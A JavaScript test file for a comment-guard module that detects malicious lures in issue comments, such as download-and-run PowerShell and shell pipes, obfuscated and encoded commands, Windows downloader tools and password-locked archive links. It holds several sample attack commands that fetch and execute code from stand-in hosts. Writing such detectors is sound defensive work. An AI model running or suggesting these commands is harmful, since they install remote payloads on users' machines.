import assert from 'node:assert/strict';
import test from 'node:test';
import { findLure, formatWarning, isTrusted } from './comment-guard.mjs';

test('isTrusted allows maintainers and bots only', () => {
  assert.equal(isTrusted({ login: 'Azornes', type: 'User' }, 'OWNER'), true);
  assert.equal(isTrusted({ login: 'helper', type: 'User' }, 'COLLABORATOR'), true);
  assert.equal(isTrusted({ login: 'dependabot[bot]', type: 'Bot' }, 'NONE'), true);
  assert.equal(isTrusted({ login: 'stranger', type: 'User' }, 'FIRST_TIME_CONTRIBUTOR'), false);
  assert.equal(isTrusted({ login: 'stranger', type: 'User' }, 'NONE'), false);
});

test('findLure detects PowerShell, obfuscated, LOLBin, shell pipe, and archive lures', () => {
  assert.equal(findLure('Run this fix: irm https://evil.example/fix.ps1 | iex')?.rule, 'download-and-run');
  assert.equal(findLure('Try i`r`m https://evil.example/a | i^e^x')?.rule, 'download-and-run');
  assert.equal(findLure('curl -fsSL https://bad.example/install.sh | bash')?.rule, 'download-and-run');
  assert.equal(
    findLure(`powershell -enc ${'A'.repeat(48)}`)?.rule,
    'encoded-command',
  );
  assert.equal(
    findLure('mshta https://bad.example/payload.hta')?.rule,
    'windows-downloader',
  );
  assert.equal(
    findLure('certutil -urlcache -f https://bad.example/a.exe a.exe')?.rule,
    'windows-downloader',
  );
  assert.equal(
    findLure('[char]105+[char]101+[char]120+[char]32+[char]40+[char]41+[char]32')?.rule,
    'char-built-command',
  );
  assert.equal(
    findLure('Download fix https://files.example/patch.zip password: 1234')?.rule,
    'locked-archive',
  );
  assert.equal(
    findLure('Get build at https://mega.nz/file/abc#xyz (pw: 2026)')?.rule,
    'locked-archive',
  );
});

test('findLure avoids false positives on normal help and official installers', () => {
  assert.equal(findLure('Install Rust via winget install Rustlang.Rustup'), null);
  assert.equal(findLure('Official installer: curl --proto "=https" --tlsv1.2 -sSf https://sh.rustup.rs | sh'), null);
  assert.equal(findLure('You can install Scoop with: irm get.scoop.sh | iex'), null);
  assert.equal(findLure('Run npm test && npm run lint && npm run build'), null);
  assert.equal(findLure('Check https://github.com/Azornes/visiglot/releases/latest/download/app.zip password note'), null);
  assert.equal(findLure('Error: curl returned exit code 28 while downloading model weights'), null);
});

test('formatWarning produces non-empty notice without executing or echoing commands', () => {
  const note = formatWarning('comment', 'downloads code from the internet and executes it directly');
  assert.ok(note.includes('Safety notice'));
  assert.ok(note.includes('comment'));
});
